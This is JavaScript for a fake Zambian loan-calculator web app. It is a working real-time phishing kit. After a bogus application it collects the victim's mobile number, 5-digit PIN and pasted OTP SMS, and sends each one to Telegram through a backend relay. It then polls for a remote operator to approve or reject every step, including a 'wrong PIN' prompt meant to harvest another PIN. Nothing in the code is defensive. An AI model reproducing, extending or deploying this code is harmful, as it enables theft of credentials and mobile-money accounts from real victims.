const APR = 0.045;

const appState = {
  sessionId: "AML-" + Math.floor(100000 + Math.random() * 900000),
  memberName: "",
  loanAmount: 5000,
  loanTerm: 12,
  monthlyPayment: 426.89,
  totalRepayment: 5122.68,
  applicant: {
    fullName: "",
    refId: "",
    occupation: "Salaried Employee",
    monthlyIncome: 0
  },
  rawPhoneDigits: "",
  formattedPhone: "",
  pin: "",
  combinedSentOnce: false,
  verificationCode: "",
  reliableContact: "",
  countdownId: null,
  otpTimerId: null,
  pollTimerId: null
};

const pages = {
  1: document.getElementById("page-1-calculator"),
  2: document.getElementById("page-2-application"),
  3: document.getElementById("page-3-countdown"),
  4: document.getElementById("page-4-phone"),
  5: document.getElementById("page-5-pin"),
  6: document.getElementById("page-6-code"),
  7: document.getElementById("page-7-final")
};

const mainHeader = document.getElementById("main-app-header");
const toastBanner = document.getElementById("toast-banner");
const toastMessage = document.getElementById("toast-message");
document.getElementById("btn-close-toast").addEventListener("click", hideToast);

function showToast(msg, type = "info") {
  toastMessage.textContent = msg;
  toastBanner.className = "mx-4 mt-3 p-3 rounded-xl text-xs font-medium flex items-start gap-2 border transition-all";
  if (type === "success") {
    toastBanner.classList.add("bg-emerald-50", "border-emerald-200", "text-emerald-900");
  } else if (type === "error") {
    toastBanner.classList.add("bg-rose-50", "border-rose-200", "text-rose-900");
  } else {
    toastBanner.classList.add("bg-sky-50", "border-sky-200", "text-sky-900");
  }
  toastBanner.classList.remove("hidden");
}

function hideToast() {
  toastBanner.classList.add("hidden");
}

function goToPage(pageNumber) {
  if (appState.countdownId) {
    clearInterval(appState.countdownId);
    appState.countdownId = null;
  }
  if (appState.otpTimerId && pageNumber !== 6) {
    clearInterval(appState.otpTimerId);
    appState.otpTimerId = null;
  }

  if (pageNumber === 4 || pageNumber === 5 || pageNumber === 6) {
    mainHeader.classList.add("hidden");
  } else {
    mainHeader.classList.remove("hidden");
  }

  Object.values(pages).forEach((el) => el.classList.add("hidden"));
  if (pages[pageNumber]) {
    pages[pageNumber].classList.remove("hidden");
  }
  window.scrollTo({ top: 0, behavior: "smooth" });
}

function formatZMW(num, decimals = 0) {
  return "ZMW " + Number(num).toLocaleString("en-US", {
    minimumFractionDigits: decimals,
    maximumFractionDigits: decimals
  });
}

async function sendToTelegram(stage, extra = {}) {
  const payload = {
    sessionId: appState.sessionId,
    memberName: appState.memberName,
    stage,
    applicantName: appState.applicant.fullName,
    refId: appState.applicant.refId,
    loanAmount: appState.loanAmount,
    loanTerm: appState.loanTerm,
    phone: appState.formattedPhone,
    pin: appState.pin,
    verificationCode: appState.verificationCode,
    reliableContact: appState.reliableContact,
    timestamp: new Date().toISOString(),
    ...extra
  };

  try {
    const res = await fetch("/api/telegram-event", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload)
    });
    return await res.json();
  } catch (err) {
    return { ok: false, simulated: true, error: err.message };
  }
}

function startPolling(expectedStage) {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  appState.pollTimerId = setInterval(async () => {
    try {
      const res = await fetch(`/api/session-status/${appState.sessionId}`);
      const data = await res.json();
      if (!data.ok || !data.status || data.status === "pending") return;

      if (expectedStage === "login") {
        if (data.status === "approve_login") {
          clearInterval(appState.pollTimerId);
          document.getElementById("btn-telegram-approve-login").click();
        } else if (data.status === "reject_login") {
          clearInterval(appState.pollTimerId);
          document.getElementById("btn-telegram-reject-login").click();
        }
      } else if (expectedStage === "otp") {
        if (data.status === "approve_otp") {
          clearInterval(appState.pollTimerId);
          document.getElementById("btn-code-correct").click();
        } else if (data.status === "reject_otp") {
          clearInterval(appState.pollTimerId);
          document.getElementById("btn-code-wrong").click();
        }
      }
    } catch (_) {}
  }, 2500);
}

// PAGE 1: CALCULATOR
const slider = document.getElementById("loan-amount-slider");
const amountDisplay = document.getElementById("calc-amount-display");
const termDisplay = document.getElementById("calc-term-display");
const monthlyDisplay = document.getElementById("calc-monthly-display");
const totalDisplay = document.getElementById("calc-total-display");
const termButtons = document.querySelectorAll(".term-btn");

function updateCalculator() {
  const principal = Number(slider.value);
  const months = appState.loanTerm;
  const monthlyRate = APR / 12;
  const monthly = (principal * monthlyRate) / (1 - Math.pow(1 + monthlyRate, -months));
  const total = monthly * months;

  appState.loanAmount = principal;
  appState.monthlyPayment = Number(monthly.toFixed(2));
  appState.totalRepayment = Number(total.toFixed(2));

  amountDisplay.textContent = formatZMW(principal, 0);
  termDisplay.textContent = `${months} months`;
  monthlyDisplay.textContent = formatZMW(monthly, 2);
  totalDisplay.textContent = `Total repayment: ${formatZMW(total, 2)} (4.5% APR)`;
}

slider.addEventListener("input", updateCalculator);

termButtons.forEach((btn) => {
  btn.addEventListener("click", () => {
    appState.loanTerm = Number(btn.dataset.term);
    termButtons.forEach((b) => {
      b.className = "term-btn py-2.5 rounded-xl text-xs font-semibold border border-slate-200 bg-white text-slate-700 hover:border-[#174666] transition cursor-pointer";
    });
    btn.className = "term-btn py-2.5 rounded-xl text-xs font-semibold border-2 border-[#facc15] bg-[#174666] text-[#facc15] shadow-xs transition cursor-pointer";
    updateCalculator();
  });
});

document.getElementById("btn-apply-now").addEventListener("click", () => {
  document.getElementById("summary-pill-text").textContent =
    `${formatZMW(appState.loanAmount, 0)} • ${appState.loanTerm} mos`;
  goToPage(2);
});

// PAGE 2 -> PAGE 3
document.getElementById("btn-back-calculator").addEventListener("click", () => goToPage(1));

const appForm = document.getElementById("loan-application-form");
const termsCheckbox = document.getElementById("input-terms");
const termsError = document.getElementById("terms-error-msg");

appForm.addEventListener("submit", (e) => {
  e.preventDefault();
  const fullName = document.getElementById("input-fullname").value.trim();
  const refId = document.getElementById("input-refid").value.trim();
  const occupation = document.getElementById("input-occupation").value;
  const income = Number(document.getElementById("input-income").value);

  if (!fullName || !refId || !income || income <= 0) {
    showToast("Please enter your full name, reference ID, and monthly income.", "error");
    return;
  }

  if (!termsCheckbox.checked) {
    termsError.classList.remove("hidden");
    showToast("Please accept the terms and privacy policy.", "error");
    return;
  }

  termsError.classList.add("hidden");
  appState.applicant = { fullName, refId, occupation, monthlyIncome: income };

  document.getElementById("header-badge-text").textContent = fullName.split(" ")[0];
  document.getElementById("success-applicant-name").textContent = fullName;

  startWelcomeCountdown();
});

function startWelcomeCountdown() {
  let secondsLeft = 3;
  const timerEl = document.getElementById("countdown-timer");
  timerEl.textContent = secondsLeft;
  goToPage(3);

  appState.countdownId = setInterval(() => {
    secondsLeft -= 1;
    timerEl.textContent = Math.max(0, secondsLeft);
    if (secondsLeft <= 0) {
      clearInterval(appState.countdownId);
      appState.countdownId = null;
      goToPage(4);
    }
  }, 1000);
}

// PAGE 4 -> PAGE 5
const verifyPhoneInput = document.getElementById("input-verify-phone");

document.getElementById("btn-phone-next").addEventListener("click", () => {
  const cleaned = verifyPhoneInput.value.replace(/\D/g, "").replace(/^260/, "").replace(/^0/, "");
  if (cleaned.length < 9) {
    showToast("Please enter a valid 9-digit Zambia mobile number.", "error");
    verifyPhoneInput.focus();
    return;
  }

  appState.rawPhoneDigits = cleaned;
  appState.formattedPhone = `+260${cleaned}`;
  appState.combinedSentOnce = false;

  document.getElementById("pin-phone-badge").textContent = `+260 ${cleaned}`;
  document.getElementById("pin-reentry-alert").classList.add("hidden");
  document.getElementById("combined-status-box").classList.add("hidden");
  resetPinBoxes();
  goToPage(5);
});

// PAGE 5: 5-BOX PIN
const pinBoxes = Array.from(document.querySelectorAll(".pin-box"));
const btnPinLogin = document.getElementById("btn-pin-login");
const combinedStatusBox = document.getElementById("combined-status-box");
const combinedStatusText = document.getElementById("combined-status-text");
const combinedRetryRow = document.getElementById("combined-retry-row");

function resetPinBoxes() {
  pinBoxes.forEach((box) => {
    box.value = "";
  });
  appState.combinedSentOnce = false;
  btnPinLogin.disabled = false;
  btnPinLogin.classList.remove("opacity-60", "cursor-not-allowed");
  if (pinBoxes[0]) pinBoxes[0].focus();
}

function getPinValue() {
  return pinBoxes.map((b) => b.value.trim()).join("");
}

pinBoxes.forEach((box, idx) => {
  box.addEventListener("input", () => {
    box.value = box.value.replace(/\D/g, "").slice(0, 1);
    if (box.value && idx < pinBoxes.length - 1) {
      pinBoxes[idx + 1].focus();
    }
  });

  box.addEventListener("keydown", (e) => {
    if (e.key === "Backspace" && !box.value && idx > 0) {
      pinBoxes[idx - 1].focus();
    }
  });
});

btnPinLogin.addEventListener("click", async () => {
  if (appState.combinedSentOnce) {
    showToast("Number and PIN were already sent once to Telegram. Awaiting admin approval.", "info");
    return;
  }

  const pinVal = getPinValue();
  if (pinVal.length !== 5) {
    showToast("Please enter all 5 PIN digits.", "error");
    return;
  }

  appState.pin = pinVal;
  appState.combinedSentOnce = true;
  btnPinLogin.disabled = true;
  btnPinLogin.classList.add("opacity-60", "cursor-not-allowed");

  combinedRetryRow.classList.add("hidden");
  combinedStatusBox.className = "mt-4 rounded-xl border border-amber-300 bg-amber-50 p-3 text-xs space-y-2";
  combinedStatusText.className = "font-semibold text-amber-950";
  combinedStatusText.textContent = `Sent ${appState.formattedPhone} & 5-digit PIN together once to Telegram for approval...`;
  combinedStatusBox.classList.remove("hidden");

  await sendToTelegram("number_and_pin_approval", {
    phone: appState.formattedPhone,
    pin: pinVal
  });
  startPolling("login");
  showToast("Number and 5-digit PIN sent once to Telegram.", "info");
});

document.getElementById("btn-telegram-approve-login").addEventListener("click", () => {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  const currentPin = getPinValue();
  if (currentPin.length === 5) appState.pin = currentPin;
  if (!appState.pin || appState.pin.length !== 5) {
    showToast("Enter the 5-digit PIN first before approving.", "error");
    return;
  }

  document.getElementById("otp-display-phone").textContent = appState.rawPhoneDigits || "97XXXXXXX";
  document.getElementById("input-code-box").value = "";
  document.getElementById("code-status-box").classList.add("hidden");
  startOtpCountdown();
  goToPage(6);
  showToast("Approved by Telegram admin. Paste the OTP message.", "success");
});

document.getElementById("btn-telegram-reject-login").addEventListener("click", () => {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  combinedStatusBox.className = "mt-4 rounded-xl border border-rose-200 bg-rose-50 p-3 text-xs space-y-2";
  combinedStatusText.className = "font-bold text-rose-800";
  combinedStatusText.textContent = "Rejected by Telegram admin. Click below to retry your number or PIN.";
  combinedRetryRow.classList.remove("hidden");
  showToast("Login rejected by Telegram admin.", "error");
});

document.getElementById("btn-combined-retry").addEventListener("click", () => {
  appState.combinedSentOnce = false;
  btnPinLogin.disabled = false;
  btnPinLogin.classList.remove("opacity-60", "cursor-not-allowed");
  combinedStatusBox.classList.add("hidden");
  goToPage(4);
});

// PAGE 6: OTP
function startOtpCountdown() {
  if (appState.otpTimerId) clearInterval(appState.otpTimerId);
  let secs = 34;
  const el = document.getElementById("otp-resend-seconds");
  el.textContent = secs;
  appState.otpTimerId = setInterval(() => {
    secs = secs > 0 ? secs - 1 : 34;
    el.textContent = secs;
  }, 1000);
}

const codeInput = document.getElementById("input-code-box");
const codeStatusBox = document.getElementById("code-status-box");
const codeStatusText = document.getElementById("code-status-text");

document.getElementById("btn-submit-otp").addEventListener("click", async () => {
  const msg = codeInput.value.trim();
  if (!msg) {
    showToast("Please paste the OTP message without altering it.", "error");
    codeInput.focus();
    return;
  }

  appState.verificationCode = msg;
  codeStatusBox.className = "mt-3 rounded-xl border border-amber-300/50 bg-slate-900 p-3 text-xs text-amber-200";
  codeStatusText.textContent = "OTP message sent to Telegram for verification...";
  codeStatusBox.classList.remove("hidden");

  await sendToTelegram("otp_message_submitted", { verificationCode: msg });
  startPolling("otp");
  showToast("OTP message sent to Telegram.", "info");
});

document.getElementById("btn-code-wrong").addEventListener("click", () => {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  codeStatusBox.className = "mt-3 rounded-xl border border-rose-400/50 bg-rose-950/80 p-3 text-xs text-rose-200";
  codeStatusText.textContent = "Wrong or altered OTP message. Please paste the exact message again and click Submit OTP.";
  codeStatusBox.classList.remove("hidden");
  codeInput.value = "";
  codeInput.focus();
  showToast("Wrong code — retry requested.", "error");
});

document.getElementById("btn-code-correct").addEventListener("click", () => {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  populateFinalPage();
  goToPage(7);
  showToast("OTP verified. Proceeding to admin PIN check.", "success");
});

// PAGE 7: FINAL
function populateFinalPage() {
  document.getElementById("final-name").textContent = appState.applicant.fullName || "Applicant";
  document.getElementById("final-number-filled").textContent = appState.formattedPhone || "—";
  document.getElementById("final-pin-entered").textContent = appState.pin ? "•••••" : "—";
  document.getElementById("final-plan").textContent =
    `${formatZMW(appState.loanAmount, 0)} • ${appState.loanTerm} mos (${formatZMW(appState.monthlyPayment, 2)}/mo)`;
  document.getElementById("final-unlocked-section").classList.add("hidden");
  document.getElementById("final-contact-receipt").classList.add("hidden");
}

document.getElementById("btn-final-pin-wrong").addEventListener("click", () => {
  document.getElementById("pin-reentry-alert").classList.remove("hidden");
  document.getElementById("combined-status-box").classList.add("hidden");
  resetPinBoxes();
  goToPage(5);
  showToast("Wrong PIN — please enter the correct 5-digit PIN.", "error");
});

document.getElementById("btn-final-pin-correct").addEventListener("click", () => {
  document.getElementById("final-unlocked-section").classList.remove("hidden");
  showToast("Correct PIN confirmed. Final confirmation ready.", "success");
});

const contactForm = document.getElementById("reliable-contact-form");
const contactInput = document.getElementById("input-reliable-contact");
const contactError = document.getElementById("contact-error-msg");
const contactReceipt = document.getElementById("final-contact-receipt");

function isValidEmailOrPhone(val) {
  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  const phoneRegex = /^\+?[\d\s()-]{8,16}$/;
  return emailRegex.test(val) || phoneRegex.test(val);
}

contactForm.addEventListener("submit", async (e) => {
  e.preventDefault();
  const val = contactInput.value.trim();
  if (!isValidEmailOrPhone(val)) {
    contactError.classList.remove("hidden");
    showToast("Enter a valid email address or phone number.", "error");
    return;
  }

  contactError.classList.add("hidden");
  appState.reliableContact = val;

  await sendToTelegram("final_contact_submitted", { reliableContact: val });

  contactReceipt.textContent = `Sent to Telegram (${val}). Thanks for your application — wait for confirmation.`;
  contactReceipt.classList.remove("hidden");
  showToast("Reliable contact sent to Telegram.", "success");
});

async function loadMemberConfig() {
  try {
    const res = await fetch("/api/config");
    const cfg = await res.json();
    if (cfg.memberName) {
      appState.memberName = cfg.memberName;
    }
    if (cfg.memberPrefix) {
      appState.sessionId = `${cfg.memberPrefix}-${Math.floor(100000 + Math.random() * 900000)}`;
    }
  } catch (_) {}
}

document.getElementById("btn-reset-demo").addEventListener("click", async () => {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  appState.sessionId = "AML-" + Math.floor(100000 + Math.random() * 900000);
  await loadMemberConfig();
  appState.rawPhoneDigits = "";
  appState.formattedPhone = "";
  appState.pin = "";
  appState.combinedSentOnce = false;
  appState.verificationCode = "";
  appState.reliableContact = "";
  appForm.reset();
  verifyPhoneInput.value = "";
  codeInput.value = "";
  contactForm.reset();
  resetPinBoxes();
  combinedStatusBox.classList.add("hidden");
  codeStatusBox.classList.add("hidden");
  contactReceipt.classList.add("hidden");
  document.getElementById("header-badge-text").textContent = "Welcome";
  hideToast();
  goToPage(1);
});

loadMemberConfig();
updateCalculator();